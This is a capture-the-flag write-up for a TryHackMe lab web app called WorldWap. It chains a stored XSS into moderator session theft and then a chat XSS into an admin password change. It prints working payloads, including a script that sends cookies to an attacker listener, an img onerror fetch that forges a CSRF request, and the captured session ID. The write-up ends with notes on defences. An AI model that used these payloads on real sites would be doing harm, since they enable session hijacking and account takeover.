# WorldWap — TryHackMe Writeup

**Room:** [What's Your Name?](https://tryhackme.com/room/whatsyourname)
**Category:** Client-Side Exploitation (Advanced Client-Side Attack module)
**Difficulty:** Medium

## Overview

This room is a client-side exploitation challenge where the goal is to take control of a web application called **WorldWap**. The attack chain involves:

1. A **stored/blind XSS** vulnerability in the user registration form.
2. A missing `HttpOnly` flag on the session cookie, allowing JavaScript to read it.
3. Using the stolen **moderator** session to access an internal chat feature.
4. A second XSS payload delivered through chat, which executes in the **admin's** browser and triggers a CSRF-style password change.
5. Full admin takeover and flag capture.

---

## 1. Enumeration

### 1.1 Nmap Scan

```bash
nmap -sV -sC 10.112.186.90 -T4
```

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-30 05:12 -0500
Nmap scan report for worldwap.thm (10.112.186.90)
Host is up (0.12s latency).
Not shown: 997 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 d4:36:09:21:fa:b8:c6:c0:5c:f5:c3:4d:59:6e:fe:3f (RSA)
|   256 71:82:78:cb:26:3e:fc:3f:8f:82:cd:ca:48:65:55:50 (ECDSA)
|_  256 87:d2:99:16:1d:0b:8d:61:b8:d5:ee:87:22:23:7e:8d (ED25519)
80/tcp   open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-title: Welcome
|_Requested resource was /public/html/
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
8081/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Nmap done: 1 IP address (1 host up) scanned in 26.26 seconds
```

**Key findings:**

| Port | Service | Notes |
|------|---------|-------|
| 22   | SSH (OpenSSH 8.2p1) | Not exploited during this room |
| 80   | Apache 2.4.41 | Redirects to `/public/html/`; serves the main `worldwap.thm` site |
| 8081 | Apache 2.4.41 | Secondary web service, hosts the login/admin side of the app |

The most important finding at this stage: nmap's `http-cookie-flags` script already flags that the **`PHPSESSID` cookie has no `HttpOnly` attribute** on port 80. This is the root cause that makes the later XSS → session theft attack possible — JavaScript running in the page can read `document.cookie` and exfiltrate the session ID.

### 1.2 Directory Enumeration (Gobuster)

```bash
gobuster dir --url http://worldwap.thm/ -w /usr/share/wordlists/dirb/common.txt
```

```
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://worldwap.thm/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.htpasswd            (Status: 403) [Size: 277]
.hta                  (Status: 403) [Size: 277]
.htaccess             (Status: 403) [Size: 277]
api                   (Status: 301) [Size: 310] [--> http://worldwap.thm/api/]
index.php             (Status: 302) [Size: 0] [--> /public/html/]
javascript            (Status: 301) [Size: 317] [--> http://worldwap.thm/javascript/]
phpmyadmin            (Status: 301) [Size: 317] [--> http://worldwap.thm/phpmyadmin/]
public                (Status: 301) [Size: 313] [--> http://worldwap.thm/public/]
server-status         (Status: 403) [Size: 277]
Progress: 4613 / 4613 (100.00%)
===============================================================
Finished
===============================================================
```

**Key findings:**

| Path | Status | Notes |
|------|--------|-------|
| `/api/` | 301 | Backend API directory — hosts `register.php` and other endpoints |
| `/javascript/` | 301 | Client-side JS source (e.g. `register.js`), readable via `view-source:` |
| `/phpmyadmin/` | 301 | Database admin panel — noted but not used in this chain |
| `/public/` | 313 | Main public-facing site root |
| `/server-status`, `.htaccess`, `.htpasswd` | 403 | Blocked, as expected — standard Apache hardening |

The `/api/` and `/javascript/` directories were the most useful here — they led directly to inspecting `register.js`, which revealed how the registration form submits data and exposed a hardcoded API key.

---

## 2. Discovering the Registration API

Viewing the page source of the registration form led to `/public/js/register.js`:

```
view-source:http://worldwap.thm/public/js/register.js
```

```javascript
function register() {
    var username = document.getElementById('username').value;
    var password = document.getElementById('password').value;
    var email = document.getElementById('email').value;
    var name = document.getElementById('name').value;
    fetch('../../api/register.php', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'X-THM-API-Key': 'e8d25b4208b80008a9e15c8698640e85'
      },
      body: JSON.stringify({
        username: username,
        password: password,
        email: email,
        name: name,
      }),
    })
    .then(response => response.json())
    .then(data => {
      if (data.error) {
        alert(data.error);
      } else {
        alert('Registration successful! Please login.');
        window.location.href = 'login.php';
      }
    })
    .catch((error) => {
      console.error('Error:', error);
    });
}
```

**Key findings:**

- Registration is submitted via a `POST` request to `/api/register.php` as JSON.
- The request requires a custom header, `X-THM-API-Key: e8d25b4208b80008a9e15c8698640e85`, which is hardcoded in client-side JS — meaning it provides no real protection and can be reused in any manually crafted request (e.g. via `curl` or Burp).
- Four user-controlled fields are sent to the backend: `username`, `password`, `email`, and `name`. These are the only injection surface for the registration flow, and became the starting point for testing XSS payloads.

Also, revisiting the vhost found during enumeration — adding `login.worldwap.thm` to `/etc/hosts` (as instructed by the room) revealed a separate login page at `login.worldwap.thm/login.php`, served on port 8081. This confirmed the application is split across multiple virtual hosts behind the same Apache instance.

The registration page itself also gave away the intended attack path, stating:

> "You can now pre-register! Your details will be reviewed by the site moderator."

This confirms that submitted registration data is viewed by a privileged user (the moderator) on the backend — making the `email` and `name` fields a strong candidate for a **blind, stored XSS** attack.

---

## 3. Confirming the Cookie Flaw

Before attempting exploitation, the session cookie was inspected via the browser's DevTools (Storage tab). This confirmed what nmap had already flagged during recon:

| Flag | Value |
|------|-------|
| `HttpOnly` | `false` |
| `Secure` | `false` |
| `SameSite` | `None` |

With `HttpOnly` set to `false`, the `PHPSESSID` cookie is readable from client-side JavaScript via `document.cookie`. This is the precondition that turns a simple XSS into a full session-hijacking vulnerability.

---

## 4. Stage 1 Exploit: Stored XSS → Moderator Session Theft

### 4.1 Payload Delivery

A listener was started on the attacker machine to catch the exfiltrated cookie:

```bash
python3 -m http.server 9001
```

The following payload was submitted in the **Email** and **Name** fields of the registration form:

```html
<script>window.location='http://192.168.132.44:9001/?'+document.cookie;</script>
```

![Registration form with XSS payload in Email and Name fields](screenshots/Screenshot%202026-11-30%20153716.png)

### 4.2 Listener Catches the Callback

Shortly after submission, the listener received an incoming request containing the session cookie — meaning the payload executed in the **moderator's** browser when they reviewed the pending registration:

```
Serving HTTP on 0.0.0.0 port 9001 (http://0.0.0.0:9001/) ...
10.112.187.71 - - [30/Nov/2026 06:53:03] "GET /?PHPSESSID=pv33v6dubn7omtb8kfv6jtol5k HTTP/1.1" 200 -
```

**Captured moderator session cookie:** `PHPSESSID=pv33v6dubn7omtb8kfv6jtol5k`

### 4.3 Hijacking the Moderator Session

The stolen `PHPSESSID` value was injected into the attacker's own browser by editing the cookie directly in DevTools → Storage → Cookies, replacing the attacker's own session value with the stolen one. Refreshing the page then authenticated the attacker's browser as the **moderator**, confirmed by the "Welcome Moderator" banner on the dashboard.

> **Note:** The initial `<script>` payload worked for cookie theft via the registration moderation review, but later had to be adapted (see Section 5) when a different field/filter blocked plain `<script>` tags — an `<img src=x onerror=...>` payload was used instead to bypass that filtering.

![Moderator session confirmed via DevTools cookie injection](screenshots/Screenshot%202026-11-30%20145407.png)

The screenshot above confirms the hijacked session: the `PHPSESSID` value (`pv33v6dubn7omtb8kfv6jtol5k`) matches the one captured by the listener, and DevTools shows `HttpOnly: false`, `Secure: false`, `SameSite: None` on the cookie — exactly the misconfiguration that made this theft possible.

---

## 5. Stage 2 Exploit: Chat XSS → Admin Takeover

### 5.1 Dead End: Change Password Is Admin-Gated

Logged in as moderator, navigating to `change_password.php` revealed the feature is intentionally restricted:

![Change Password page blocked for moderator](screenshots/Screenshot%202026-11-30%20151020.png)

> "This feature is under development and works only if you are logged in as an admin."

This ruled out directly changing the password as moderator, but pointed toward needing to act **as the admin** — which meant finding a way to execute code in the admin's browser context instead.

### 5.2 Pivoting Through the Chat Feature

As moderator, a **chat application** was accessible (`login.worldwap.thm:8081/chat.php`), including a conversation with an **"Admin Bot"** contact. This bot represents the admin user and is the delivery mechanism for reaching their authenticated browser session.

![Chat interface with Admin Bot, showing payload messages](screenshots/Screenshot%202026-11-30%20150714.png)

Testing revealed the chat **auto-converts plain URLs into clickable links** — visible in the screenshot, where the second message (an identical payload with a leading `http://` made parseable as a URL) was automatically turned into a hyperlink by the chat's rendering, while the first attempt was not. This auto-linkification behavior had to be accounted for when crafting a payload that would actually execute as code in the admin bot's context, rather than just render as inert text or an inert link.

### 5.3 Final Payload — CSRF via XSS

The following payload was sent in the chat to the Admin Bot:

```html
<img src="x" onerror="
  fetch('http://worldwap.thm:8081/change_password.php', {
    method: 'POST',
    credentials: 'include',
    headers: {'Content-Type': 'application/x-www-form-urlencoded'},
    body: 'new_password=tryhackme'
  });
">
```

**How this works:**

- The `<img src="x">` deliberately fails to load (there is no image at `x`), which triggers the `onerror` event handler.
- The `onerror` handler contains a `fetch()` call that submits a `POST` request to `change_password.php`.
- Critically, `credentials: 'include'` tells the browser to attach cookies for the target domain automatically. Since this code executes **inside the admin's authenticated browser session** (when the admin bot views/renders the chat message), the browser automatically attaches the **admin's own valid session cookie** to the request.
- The backend sees a legitimate, authenticated request to change the password — with no CSRF token required — and accepts it.

This is effectively **CSRF delivered via XSS**: the XSS is the delivery mechanism to execute arbitrary JavaScript in the admin's browser, and the forged request itself is a classic CSRF (no token, relies solely on ambient session cookies).

### 5.4 Admin Takeover

After sending the payload, logging in with:

```
Username: admin
Password: tryhackme
```

...succeeded, confirming full admin access.

![Admin dashboard showing the captured flag](screenshots/Screenshot%202026-11-30%20151020.png)

---

## 6. Flag

```
AdM!nP@wnEd
```

The flag was displayed directly in the admin dashboard header and sidebar after logging in as `admin`.

---

## 7. Lessons Learned / Root Causes

This room's full compromise chain was enabled by a small number of distinct misconfigurations, each compounding the next:

1. **Missing `HttpOnly` flag on the session cookie.**
   The single most critical flaw. Without it, any XSS anywhere in the application becomes a full session-hijacking vulnerability. Even nmap's default scripts caught this during basic recon — a strong reminder to check cookie flags early.

2. **No input sanitization on the `name` and `email` registration fields.**
   User-supplied data was stored and later rendered without encoding, allowing a blind stored XSS to execute in the moderator's browser when they reviewed pending registrations.

3. **Inconsistent/partial filtering of injection payloads.**
   `<script>` tags appear to have been filtered or blocked in at least one context, but event-handler-based XSS (`<img src=x onerror=...>`) was not — a common and easily missed gap in blocklist-style filtering. Allowlisting safe HTML (or encoding all user input by default) would have prevented both.

4. **No CSRF protection on `change_password.php`.**
   The endpoint trusted the presence of a valid session cookie alone, with no CSRF token tied to the form. This meant that once arbitrary JavaScript could execute in the admin's browser (via the chat XSS), forging the password-change request was trivial.

5. **Chat feature trusted and rendered user-controllable content reaching a privileged bot/user.**
   The "Admin Bot" processing messages sent to it created a direct bridge from a lower-privileged account (moderator) into the admin's authenticated browser context — effectively acting as an automated victim for the final XSS/CSRF payload.

**Takeaway:** No single flaw here was catastrophic in isolation — missing `HttpOnly`, incomplete input filtering, and missing CSRF tokens are all common, individually "minor" issues. Chained together, they escalated a basic registration form into full administrative takeover of the application. This is a good illustration of why defense-in-depth matters: fixing any *one* of these four issues would have broken the entire attack chain.

---

## Tools Used

- `nmap` — service/version enumeration, cookie flag detection
- `gobuster` — directory brute-forcing
- Firefox DevTools — cookie inspection and session hijacking
- `python3 -m http.server` — listener for blind XSS callback
- Browser Developer Tools (Storage tab) — reading and editing cookies directly

---

*Writeup by [Abdalaziz Altrkawi] — completed as part of TryHackMe's "What's Your Name?" room.*
